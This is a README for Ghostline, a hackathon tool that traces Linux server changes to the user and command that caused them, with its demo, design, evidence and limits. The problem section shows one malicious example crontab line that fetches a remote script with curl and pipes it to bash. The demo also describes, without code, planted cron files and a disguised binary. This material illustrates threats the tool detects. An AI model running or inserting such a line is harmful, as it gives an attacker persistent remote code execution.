<div align="center">

<a href="https://youtu.be/PQ5zpMROuug"><img src="docs/images/banner.png" alt="Ghostline: who did this? Every change on a Linux server traced to the person and command" width="820"></a>

# Ghostline

**Every change on your Linux server, traced to the person who made it.**

When a cron job, SSH key, listening port, process or config file changes, Ghostline tells you **who** did it, **from where** and **with which exact command**. When nobody typed it, it says *"no human session"* and raises the alarm.

**Code Olympics · Edition 03 · Freestyle lane**

[▶ Watch the 2-minute demo](https://youtu.be/PQ5zpMROuug) · [Try it in one command](#try-it-in-one-command) · [Screenshots](#screenshots) · [Proof](#proof-every-number-is-checked) · [Pros and cons](#pros-and-cons) · [For judges](JUDGES.md)

![Go 1.26](https://img.shields.io/badge/Go-1.26-00ADD8?logo=go&logoColor=white)
![Linux](https://img.shields.io/badge/Linux-amd64-333?logo=linux&logoColor=white)
![Windows WSL2](https://img.shields.io/badge/Windows-WSL2-0078D6?logo=windows&logoColor=white)
![eBPF](https://img.shields.io/badge/eBPF-optional-8b7cf6)
![License MIT](https://img.shields.io/badge/license-MIT-green)

</div>

---

## Contents

- [The problem](#the-problem)
- [What Ghostline does](#what-ghostline-does)
- [Demo video](#demo-video)
- [Try it in one command](#try-it-in-one-command)
- [Screenshots](#screenshots)
- [How it works](#how-it-works)
- [Proof: every number is checked](#proof-every-number-is-checked)
- [Pros and cons](#pros-and-cons)
- [How it differs from auditd, osquery and Falco](#how-it-differs-from-auditd-osquery-and-falco)
- [Install on a real server](#install-on-a-real-server)
- [Design decisions](#design-decisions)
- [How AI tools were used](#how-ai-tools-were-used)
- [Honest limits](#honest-limits)
- [Hackathon requirements](#hackathon-requirements)
- [Repository map](#repository-map)
- [License](#license)

## The problem

It's 3 AM and a new line shows up in root's crontab:

```
*/5 * * * * curl -s http://198.51.100.66/x.sh | bash
```

The first question is always **"who did this?"** The answer exists in pieces: shell history, login records, the process tree, the file that changed. Joining them by hand means grepping logs and asking around in chat. In our demo run, the server's own records tie **0 of 9** changes to a person, and its shell history keeps **2 secrets in plain text**.

## What Ghostline does

> **Trigger:** a listener, cron job, SSH key, user, service, process or watched config file changes on the server.<br>
> **Action:** Ghostline joins the change to the shell session and command that caused it.<br>
> **Result:** an alert or file diff that names the user, SSH source and command, or says "no human session" and raises the severity.

| | |
|---|---|
| 🕵️ **Who did it** | User, SSH source IP and the exact command, for every change |
| 👻 **No human session** | Changes nobody typed (droppers, compromised services) are flagged as critical |
| 🔒 **Secrets masked** | Tokens and passwords are replaced with `****` before anything is stored |
| 🧾 **File diffs** | The before and after of every watched file, with the command that wrote it |
| 🗺️ **Live map** | Every app, the ports it opens and what it talks to, with a time slider |
| ✅ **Approve or reject** | An inbox for changes; every decision is sent off the server |
| ⛓️ **Tamper-evident** | A hash-chained audit log whose head leaves the server with every alert |
| 💡 **Explains itself** | "What is this program?" in plain language, plus a suggested fix that is never run for you |

Everything else Ghostline does is listed in [EXTRAS.md](EXTRAS.md), each with how it was verified.

## Demo video

<a href="https://youtu.be/PQ5zpMROuug"><img src="docs/images/demo-grade.jpg" alt="A real run of ./demo.sh ending with GRADE ghostline: 9/9" width="820"></a>

**[▶ Watch the 2-minute demo on YouTube](https://youtu.be/PQ5zpMROuug)** (channel: [@beTheNOOB](https://www.youtube.com/@beTheNOOB)). It shows a real `./demo.sh` run, the live dashboard, the independent grader and the test results.

## Try it in one command

You need **Linux and Docker**. No Go, no API keys, no accounts. On Windows, use **WSL2 (Ubuntu) with Docker**, and clone inside your WSL home folder, not under `/mnt/c`.

```sh
git clone https://github.com/beTheNoob/ghostline.git
cd ghostline
./demo.sh          # or: sudo ./demo.sh if your user cannot use Docker
```

In about a minute it:

1. builds Ghostline (with Go if you have it, otherwise in a `golang` container);
2. plays an attack in a throwaway container: someone "SSHes in" from 10.0.0.5 and makes 6 changes, then a background job with no terminal plants a cron file and a binary named like a kernel thread;
3. prints what Ghostline reported and grades it against [`e2e/ground-truth.json`](e2e/ground-truth.json) with an independent grader;
4. leaves the dashboard running at the link it prints.

| Option | What it does |
|---|---|
| `./demo.sh --ebpf` | the same story with the eBPF probes on |
| `./demo.sh --no-keep` | run, grade and clean up |
| `./demo.sh stop` | remove the demo container |

[JUDGES.md](JUDGES.md) lists things to try once it is running, including ways to try to break it.

## Screenshots

All screenshots are from a real `./demo.sh` run.

**Overview.** What changed, and who changed it. Seven critical changes, and how many had no person behind them.

![Overview](docs/images/overview.png)

**Who did it.** The crontab alert names root over SSH from 10.0.0.5 and the exact `echo` command, shows the file diff, and shows the terminal session around it with both secrets masked.

![Alert detail: who did it](docs/images/alert-who-did-it.png)

**No human session.** The planted cron file has no person behind it, so it is critical, with a suggested fix that Ghostline never runs itself.

![Alert detail: no human session](docs/images/alert-no-human-session.png)

<details>
<summary><b>More screenshots: "What is this program?", map, timeline</b></summary>

**What is this program?** The disguised `kworker` binary, explained in plain language.

![Alert detail: what is this program](docs/images/alert-what-is-this.png)

**Map.** Every app, its ports and connections, and persistence (cron jobs, SSH keys, services) at the bottom.

![Map](docs/images/map.png)

**Timeline.** Every captured command, server change and file edit, in order. Tick commands to turn them into a runbook.

![Timeline](docs/images/timeline.png)

</details>

## How it works

![How it works: four sources, one attribution chain, four outputs](docs/images/how-it-works.jpg)

One static Go binary watches four sources:

- **Shell hooks:** a small bash/zsh hook records every interactive command, who typed it and from where.
- **eBPF probes** (optional): `exec` and TCP `connect` in the kernel, so short-lived processes are caught too.
- **The process table:** `/proc`, with parents, sessions and the login uid.
- **File changes:** fanotify and inotify, with diffs.

It joins them into one chain, **change → process → command → session → login**, and reports through the dashboard, alerts and webhooks, the audit log and the CLI. A walkthrough of the code, following one change from keystroke to alert, is in [docs/ARCHITECTURE.md](docs/ARCHITECTURE.md).

## Proof: every number is checked

| Headline | Result | Proof |
|---|---|---|
| Ground-truth changes traced to the right person and command | **9 of 9** in each of 3 runs, with eBPF on, and in the one-command judge demo | `evidence/grade-*.md`, `evidence/judge-demo.txt` |
| Changes with no human behind them flagged as such | **3 of 3** | same |
| Wrong-person attributions (unsafe answers) | **0** | same |
| Planted secrets that reached Ghostline's output | **0** | same |
| Baseline: what the server records on its own | 0 of 9 traced, both secrets in plain text in shell history | same |
| Real service install, a real SSH login traced to its command, restart, kill, uninstall | **42 of 42** checks (systemd on Ubuntu, OpenRC on Alpine) | `evidence/install-check.txt` |
| Every CLI command, with good and hostile input (install, uninstall and agent are covered by the install check) | **87 of 87** | `evidence/cli-check.txt` |
| Every dashboard page and button, in Chrome | **31 of 31** | `evidence/ui-check.txt` |
| Audit log tampering caught (edit, delete, re-link, truncate, rewrite) | **7 of 7** cases | `internal/store/audit_test.go`, demo trace |
| Parsers and secret masking fuzzed | **6 of 6** targets clean, no crash and no secret leak | `evidence/fuzz.txt` |
| Tested on Windows | `./demo.sh` and `./demo.sh --ebpf` both 9 of 9 on WSL2 (kernel 6.6) | |
| Cost | $0: no paid services, no API keys, no model calls | |

The grader ([`e2e/grade`](e2e/grade/main.go)) is independent of Ghostline's code and scores each run against [`e2e/ground-truth.json`](e2e/ground-truth.json), which is written from the demo script. Every number above is sourced in [CLAIMS.md](CLAIMS.md), and [JUDGES.md](JUDGES.md) maps each rubric criterion to the command that proves it. The evidence files are hash-locked: `cd evidence && sha256sum -c SHA256SUMS`.

### Checks you can run

| Command | What it does | Needs |
|---|---|---|
| `./demo.sh` | build, run the demo story, grade it, keep the dashboard up | Docker |
| `make test` | unit and integration tests | Go |
| `make fuzz` | fuzz the parsers and secret masking, 30 s each | Go |
| `make lint` | `go vet` and `gofmt` | Go |
| `sudo e2e/run-demo.sh` | the demo story, printed | Docker |
| `sudo make e2e` | the demo, graded, plus live eBPF probes and alert channels | Docker, root |
| `sudo make install-check` | real install under systemd (Ubuntu) and OpenRC (Alpine), with a real SSH login | Docker, root |
| `sudo make cli-check` | every CLI command with good and hostile input | Docker, root |
| `sudo make ui-check` | every dashboard page and button in headless Chrome | Docker, Node 18+, Chrome |
| `sudo make evidence` | all of the above, written to `evidence/` with a SHA256SUMS file | all of the above |

Behind a TLS-inspecting proxy, set `EXTRA_CA=/path/to/ca.crt`; if Docker Hub rate-limits you, set `REGISTRY=mirror.gcr.io/library/`.

## Pros and cons

| ✅ Advantages | ⚠️ Disadvantages |
|---|---|
| Answers "who did this?" directly: user, SSH source and exact command, joined automatically | Only interactive **bash and zsh** commands are captured one by one; fish, plain `sh` and commands inside scripts are traced through the process tree instead |
| Flags changes that **no person** made, which is what droppers and compromised services look like | Someone with **root** can still blind it; Ghostline makes tampering loud (alerts, heartbeat, anchored audit log), not impossible |
| **Secrets masked** before storage, in typed commands and process command lines | Tested on **one scenario we wrote** (9 changes); it is not a benchmark |
| **One static binary**, no cloud, no API keys, $0 to run; works in containers and on WSL2 | **Linux amd64 only**; no fleet view, no macOS or Windows agent |
| **Never acts on its own**: suggested fixes are printed, never run | eBPF has been checked on **two kernels** (6.18 and WSL2 6.6); other kernels fall back to `/proc` polling |
| **Tamper-evident** audit log whose head leaves the server with every alert | A busy real server will raise **more alerts** while the baseline settles |
| Plain-language explanations and an approve/reject inbox; decisions are sent off the server | Email, Slack and Discord alerts were tested against **local stand-ins**, not the real services |
| Every claim is checked by an independent grader and hash-locked evidence | Everything so far has run in **containers and WSL2**, not yet on a real VM (checklist in [docs/TESTING.md](docs/TESTING.md)) |

The full list is under [Honest limits](#honest-limits).

## How it differs from auditd, osquery and Falco

These are mature tools, and Ghostline is not a replacement for them. They record or match low-level events. Ghostline starts from the change in server state and answers who caused it.

| | auditd | osquery | Falco | **Ghostline** |
|---|---|---|---|---|
| Notices a new cron line, SSH key or port | with watch rules you write | when you query for it | with rules (some ship by default) | **yes, by default** |
| Ties the change to the command typed over SSH | by hand, with `ausearch` | no | process ancestry, not the typed command | **yes** |
| Says when no person made a change | not built in | not built in | not built in | **yes, and raises the severity** |
| Masks secrets in captured commands | no | no (`shell_history` is raw) | no | **yes** |

- **auditd** records the system calls you write rules for, with the login user id (`auid`) and session of each process, and `pam_tty_audit` can record what was typed for `aureport --tty`. Ghostline reads the same kernel session id as one of its clues.
- **osquery** answers SQL queries about the system: listening ports, crontabs, SSH keys, users. Process and socket events need the audit subsystem, which is off by default (`--disable_audit=true`).
- **Falco** raises an alert when a system call matches a rule, with fields such as `user.loginuid`, `proc.cmdline` and the process ancestors (`proc.aname`). It does not keep a model of the server to tell what is new.

We have not run auditd, osquery or Falco side by side with Ghostline; this comparison comes from their documentation ([pam_tty_audit](https://www.man7.org/linux/man-pages/man8/pam_tty_audit.8.html), [osquery process auditing](https://osquery.readthedocs.io/en/stable/deployment/process-auditing/), [Falco fields](https://falco.org/docs/reference/rules/supported-fields)).

## Install on a real server

You need Linux and Go 1.26+ (fetched automatically by `go` 1.21+).

```sh
make build                                 # static binary in bin/ghostline
make test                                  # unit tests
sudo ./bin/ghostline install --learn 24h   # binary, systemd or OpenRC service, shell hook
ghostline web                              # dashboard link with its access token
ghostline doctor                           # what works on this machine, and why not
```

The dashboard listens on `127.0.0.1:7717`; from your laptop use `ssh -L 7717:127.0.0.1:7717 you@server`. Open a new shell so the command hook loads. `sudo ghostline uninstall --purge` removes everything.

## Design decisions

- **Go, one static binary.** Install is copying one file. Pure-Go SQLite and cilium/ebpf mean no cgo; the eBPF object is compiled once and embedded. Release builds are linux/amd64 only, because that is the only platform the checks above run on.
- **/proc first, eBPF as an accelerator.** Polling /proc works everywhere, including containers. eBPF (exec and TCP connect tracepoints) catches short-lived processes and triggers an immediate scan. The probes report pids in the agent's own pid namespace, so they match /proc inside a container too. `doctor` says which mode is active.
- **Commands are captured by the shell.** A small bash/zsh hook in interactive shells appends to a per-shell spool file in a sticky, write-only directory. The agent checks that each file's owner matches the uid in its name, so one user cannot forge another's commands. Secrets are masked inside the agent before anything is stored, both in typed commands and in every process command line Ghostline reads.
- **Attribution is a ranked chain of evidence.** A captured shell in the process ancestry beats the kernel audit session id, which beats container, cron and package-manager detection, then the systemd unit, then the login session. For file writes, fanotify gives the writer. If nothing human is found the answer is "no human session", and for persistence changes that raises the severity.
- **Least power: Ghostline never acts.** Suggested fixes are printed, never run, and the dashboard has no "kill" button. The only processes Ghostline starts are `systemctl`/`rc-service` during install and a read-only `rpm -qf` lookup. `e2e/guardrail_test.go` fails if any other file starts a process.
- **Root is the trust boundary, so evidence leaves the box.** Anyone with root can tamper with a monitor. So every approve/reject/snooze, and every change to Ghostline itself, is pushed to email and signed webhooks right away, with who decided set by the server, never by the client. An optional heartbeat makes silence visible.
- **A hash-chained audit log, anchored off the server.** Every alert, decision, baseline change and description is appended to a chain where each entry's SHA-256 covers the one before. Editing, deleting or re-linking an entry breaks the chain at that point. Root could rebuild the whole chain, so the current head (`seq:hash`) goes out with every email and webhook, and `ghostline audit verify --anchor seq:hash` proves the log still contains it, unchanged.
- **Refuse bad input.** Every API route and CLI command rejects malformed ids, durations, scopes, formats and bodies with a clear error instead of guessing.
- **Local-only dashboard.** 127.0.0.1 by default, a random token passed in the URL fragment, so it never appears in a request URL or a server log, a custom header required for state changes, and a strict CSP.

## How AI tools were used

Ghostline was built with Claude (Claude Code) acting as developer and architect, directed by the team. The team set the product scope, the hackathon requirements and what was out of scope; Claude chose the stack, designed the architecture and wrote the code, tests, eBPF program, dashboard, grader, checks and docs. Every feature was checked by running it: unit tests, real shell sessions, the eBPF probes as root, real service installs, the container demo, the independent grader, and a browser driving the dashboard. Bugs found that way were fixed and covered by tests. The team reviews the code and can explain every part of it, as the rules require; [docs/ARCHITECTURE.md](docs/ARCHITECTURE.md) walks through it package by package.

The demo video was also made with AI tools: Claude wrote the script, built the graphics and recorded the real terminal run and dashboard; the voice-over was generated with the open-source Kokoro text-to-speech model. The background music is "Information Flow" by Aylex, from [Free To Use](https://freetouse.com/music).

## Honest limits

- **Everything runs in containers.** The demo's "SSH session" is an interactive `bash -i` with `SSH_CONNECTION` set, so that the story is the same on every machine. The install check adds a real sshd and a real key login, under real systemd and OpenRC, but still inside containers. Nobody has yet run the manual checklist in [docs/TESTING.md](docs/TESTING.md) on a real VM for this version.
- **Only interactive bash and zsh are captured.** Commands inside scripts and `bash -c` are not captured one by one; changes they make are attributed through the process tree instead (the script, its session, or "no human session"). Other login shells (Alpine's default `sh`, fish) are not captured at all; `doctor` lists the accounts that use one.
- **The baseline is a narrow one.** It is what the demo container records by itself: shell history, file owners and process owners. The container has no `auth.log`; on a real server `auth.log` would show the SSH login, but still not which command made which change.
- **One scenario, written by us.** The rules provide no official test inputs, so the ground truth is our own scenario with 9 changes. It is not a benchmark.
- **Noise is measured on our scenario only.** The graded /proc runs have no alerts outside the ground truth. With eBPF on, Ghostline also sees short-lived commands: the `python3` download and its connection to the web server, and on some machines (WSL2) the `curl` request too. These are real and traced to the right command, but they are not in the ground truth. A busy real server will produce more alerts while the baseline settles.
- **Root can still blind it.** Ghostline makes tampering loud (alerts, last-gasp alert, heartbeat, the anchored audit log), not impossible. The audit log only proves a rewrite if someone kept an anchor that left the server.
- **Alert channels are tested against local stand-ins.** Email, Slack and Discord formats are checked against fake servers and the built-in receiver, not real Slack or Discord.
- **eBPF is checked on two kernels.** Linux 6.18 and the WSL2 kernel 6.6. Other kernels fall back to /proc polling if the probes do not load (`doctor` says so), unless the config requires eBPF.
- **Linux amd64 only.** Kubernetes pods (which run on containerd, not the Docker API) are not grouped. No fleet view, no macOS or Windows agent, no automatic blocking.

## Hackathon requirements

How this repository meets the Code Olympics Edition 03 rules. [RUBRIC.md](RUBRIC.md) has the full checklist and [JUDGES.md](JUDGES.md) maps each scoring criterion to the command that proves it.

| Requirement | Where it is met |
|---|---|
| Public GitHub repository | [github.com/beTheNoob/ghostline](https://github.com/beTheNoob/ghostline) |
| README names the discipline | Top of this page: **Freestyle lane** |
| README says how to run the project | [Try it in one command](#try-it-in-one-command) and [Install on a real server](#install-on-a-real-server) |
| README explains the decisions behind it | [Design decisions](#design-decisions) |
| A live link, a build or a short video | A build: `./demo.sh` and `make build`. A video: [demo on YouTube](https://youtu.be/PQ5zpMROuug) |
| README says how AI tools were used | [How AI tools were used](#how-ai-tools-were-used) |
| Someone on the team can explain every part of the code | [docs/ARCHITECTURE.md](docs/ARCHITECTURE.md) |
| Any language; libraries allowed in Freestyle | Go, with pure-Go SQLite and cilium/ebpf |
| Freestyle: an idea nobody asked for, carried far enough to be used | Installs as a service, has a dashboard, alerts and an audit log; see [EXTRAS.md](EXTRAS.md) |
| Scoring: functionality, discipline mastery, code quality, innovation | [JUDGES.md](JUDGES.md), criterion by criterion |

## Repository map

| Path | What is in it |
|---|---|
| `cmd/ghostline/` | the CLI and agent entry point |
| `internal/` | one package per concern: capture, collect, ebpf, engine, store, web, notify, … |
| `internal/web/static/` | the dashboard (plain HTML, CSS and JavaScript) |
| `e2e/` | the demo story, ground truth, independent grader, install, CLI and UI checks |
| `evidence/` | recorded runs of every check, hash-locked by `SHA256SUMS` |
| `docs/` | [ARCHITECTURE.md](docs/ARCHITECTURE.md), [TESTING.md](docs/TESTING.md), README images |
| `demo.sh` | the one-command demo |

## License

MIT, see [LICENSE](LICENSE).
